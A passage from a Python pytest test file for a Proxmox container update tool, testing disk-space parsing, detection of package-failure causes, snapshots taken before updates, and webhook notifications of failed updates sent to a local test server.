    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: (0, "1.0.0"))
    app = c.app_status("1", {"name": "App", "version_cmd": "app -v", "repo": "owner/app"}, "", {})
    assert app["error"] == "latest_version_unavailable"


# ---------------------------------------------------------------- disk space

@pytest.mark.parametrize("line, expected", [
    ("/dev/mapper/pve-vm--120--disk--0  4046560 3500000 326656  92% /", {"size": 4143677440, "free": 334495744, "percent": 92}),
    ("                      3040000 912793 1887436  33% /", {"size": 3112960000, "free": 1932734464, "percent": 33}),
    ("/dev/x 100 100 0 100% /", {"size": 102400, "free": 0, "percent": 100}),
    ("df: /: cannot read", None),
])
def test_one_command_tells_what_a_container_is(monkeypatch, line, expected):
    header = "Filesystem 1024-blocks Used Available Capacity Mounted on\n"
    calls = []
    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: calls.append(a) or (0, f"os=debian\nhelper_script\n{header}{line}"))
    assert c.container_info(120) == ("debian", True, expected) and len(calls) == 1
    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: (0, f"os=\n{header}{line}"))
    assert c.container_info(120) == ("unknown", False, expected)
    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: (124, ""))
    assert c.container_info(120) == ("unknown", False, None)


@pytest.mark.skipif(shutil.which("sh") is None or not c.Path("/etc/os-release").exists(), reason="needs Linux")
def test_the_information_script_on_a_real_system(monkeypatch):
    monkeypatch.setattr(c, "pct_exec", lambda ctid, script, timeout: c.run(["sh", "-c", script]))
    osid, helper, disk = c.container_info(1)
    assert osid not in ("", "unknown") and helper is False and disk["size"] > disk["free"] > 0


# ---------------------------------------------------------------- cause of a failure

DPKG_FAILED = "E: Sub-process /usr/bin/dpkg returned an error code (1)"
CHROME = "/var/cache/apt/archives/google-chrome-stable_159.0.8154.112-1_amd64.deb"


@pytest.mark.parametrize("lines, expected", [
    ([f"dpkg: error processing archive {CHROME} (--unpack):",
      " cannot copy extracted data for './opt/x' to '/opt/x.dpkg-new': failed to write (No space left on device)",
      "Errors were encountered while processing:", f" {CHROME}", DPKG_FAILED], "disk full (google-chrome-stable)"),
    (["E: You don't have enough free space in /var/cache/apt/archives/."], "disk full"),
    (["dpkg: error processing package sudo (--configure):",
      " installed sudo package post-installation script subprocess returned error exit status 1", DPKG_FAILED],
     "package error (sudo): installed sudo package post-installation script subprocess returned error exit status 1"),
    (["E: Could not get lock /var/lib/dpkg/lock-frontend. It is held by process 12 (apt)"],
     "package manager locked by another process"),
    (["E: dpkg was interrupted, you must manually run 'dpkg --configure -a' to correct the problem."],
     "earlier installation interrupted, run dpkg --configure -a"),
    (["Temporary failure resolving 'deb.debian.org'", "write failed: No space left on device"], "disk full"),
    (["E: Some index files failed to download. They have been ignored, or old ones used instead."],
     "package repository unreachable"),
    (["something else went wrong"], "something else went wrong"),       # not recognized: the last line, as before
])
def test_a_failure_reports_its_cause_instead_of_the_last_line(lines, expected):
    shipper = Shipper()
    code, last, _ = c.stream_process(python_command(f"print({chr(10).join(lines)!r}); raise SystemExit(100)"),
                                     "[CT 120] ", shipper, 20)
    assert (code, last) == (100, expected)
    assert ("Cause: " in shipper.text) is (expected != lines[-1])


def test_a_success_never_reports_a_cause():
    shipper = Shipper()
    result = c.stream_process(python_command("print('W: Temporary failure resolving x'); print('done')"), "", shipper, 20)
    assert result == (0, "done", False) and "Cause" not in shipper.text


def test_a_failed_docker_stack_says_that_the_disk_is_full(monkeypatch):
    docker_env(monkeypatch)
    monkeypatch.setattr(c, "stream_process", lambda *a, **k: (1, "disk full", False))
    assert "web: disk full" in run_docker()[0]["message"]


# ---------------------------------------------------------------- snapshot before an update

LISTING = """`-> before-migration            2026-01-02 10:00:00     mine
 `-> lxcw_20261101120000         2026-11-01 12:00:00     lxc-update-watch: before an update
  `-> lxcw_20261201120000        2026-12-01 12:00:00     lxc-update-watch: before an update
   `-> lxcw_20261226120000       2026-12-26 12:00:00     lxc-update-watch: before an update
    `-> current                                          You are here!"""


def snapshot_env(monkeypatch, fail=()):
    commands = chain_env(monkeypatch, fail=fail)
    monkeypatch.setattr(c, "run", lambda cmd, timeout=120: (0, LISTING if "listsnapshot" in cmd else ""))
    return commands


def test_snapshot_keeps_the_last_two_and_never_touches_the_others(monkeypatch):
    commands = snapshot_env(monkeypatch)
    assert c.snapshot_container(101, Shipper()) == (True, "")
    assert commands[0][:3] == ["pct", "snapshot", "101"] and c.SNAPSHOT_RE.fullmatch(commands[0][3])
    assert commands[1:] == [["pct", "delsnapshot", "101", "lxcw_20261101120000"]]


def test_a_snapshot_that_cannot_be_removed_does_not_stop_the_update(monkeypatch):
    snapshot_env(monkeypatch, fail=("delsnapshot",))
    shipper = Shipper()
    assert c.snapshot_container(101, shipper)[0] is True and "remove it by hand" in shipper.text


JOBS = [{"action": "upgrade_os"}, {"action": "update_apps"}, {"action": "update_docker"},
        {"action": "update_chain", "actions": ["upgrade_os", "update_docker"],
         "targets": {"upgrade_os": [101], "update_docker": [101]}}]


def run_whole_job(monkeypatch, job, config=None):
    """Run a job through run_job; returns the results sent to the service."""
    sent = []
    monkeypatch.setattr(c, "server_call", lambda config, method, path, body=None, timeout=15:
                        sent.append(body["results"]) if path.endswith("/result") else {})
    c.run_job(config or {}, {"id": "x", "ctids": [101], **job})
    return sent[0]


@pytest.mark.parametrize("job", JOBS, ids=lambda job: job["action"])
def test_every_kind_of_job_takes_one_snapshot_first_when_asked(monkeypatch, job):
    commands = snapshot_env(monkeypatch)
    assert run_whole_job(monkeypatch, {**job, "snapshot": True})[0]["ok"] is True
    assert commands[0][:2] == ["pct", "snapshot"] and sum(cmd[1] == "snapshot" for cmd in commands) == 1
    commands.clear()
    run_whole_job(monkeypatch, job)
    assert commands and not any(cmd[1] == "snapshot" for cmd in commands)


@pytest.mark.parametrize("job", JOBS, ids=lambda job: job["action"])
def test_nothing_is_updated_when_the_snapshot_fails(monkeypatch, job):
    commands = snapshot_env(monkeypatch, fail=("snapshot",))
    result = run_whole_job(monkeypatch, {**job, "snapshot": True})[0]
    assert result["ok"] is False and "snapshot failed, nothing was updated" in result["message"]
    assert len(commands) == 1


# ---------------------------------------------------------------- notification of the failures

FAILED = [{"label": "CT 120 flaresolverr", "ok": False, "message": "disk full (google-chrome-stable)"},
          {"label": "CT 101 a", "ok": True, "message": "done"}]


@pytest.fixture
def webhook():
    """A local HTTP server that records what it receives; `status` is its answer."""
    received = []

    class Handler(http.server.BaseHTTPRequestHandler):
        status = 200

        def do_POST(self):
            received.append((dict(self.headers), self.rfile.read(int(self.headers["Content-Length"])).decode()))
            self.send_response(self.status)
            self.end_headers()

        def log_message(self, *args):
            pass

    server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{server.server_port}/secret-topic", received, Handler
    server.shutdown()
    server.server_close()


def test_failures_are_notified_as_text_or_json(webhook):
    url, received, _ = webhook
    c.notify_failures({"notify_url": url, "notify_token": "tk"}, FAILED)
    headers, body = received[0]
    assert headers["Title"].startswith("lxc-update-watch: 1 update(s) failed") and headers["Authorization"] == "Bearer tk"
    assert body == "CT 120 flaresolverr: disk full (google-chrome-stable)"
    c.notify_failures({"notify_url": url, "notify_format": "json"}, FAILED)
    headers, body = received[1]
    assert json.loads(body)["message"].startswith("CT 120") and "Authorization" not in headers


def test_no_notification_without_a_failure_or_an_address(webhook):
    url, received, _ = webhook
    c.notify_failures({"notify_url": url}, FAILED[1:])
    c.notify_failures({}, FAILED)
    assert received == []


def test_a_notification_that_fails_is_only_printed_without_the_address(webhook, capsys):
    url, _, handler = webhook
    handler.status = 403
    for address in (url, "http://127.0.0.1:1/secret-topic", "file:///secret-topic", "http://[secret-topic"):
        c.notify_failures({"notify_url": address}, FAILED)
    errors = capsys.readouterr().err
    assert errors.count("Could not send the notification") == 4 and "HTTP 403" in errors and "secret-topic" not in errors


def test_a_job_with_failures_sends_its_result_then_the_notification(monkeypatch, webhook):
    url, received, _ = webhook
    snapshot_env(monkeypatch, fail=("snapshot",))
    assert run_whole_job(monkeypatch, {**JOBS[0], "snapshot": True}, {"notify_url": url})[0]["ok"] is False
    assert "CT 101 a: snapshot failed" in received[0][1]
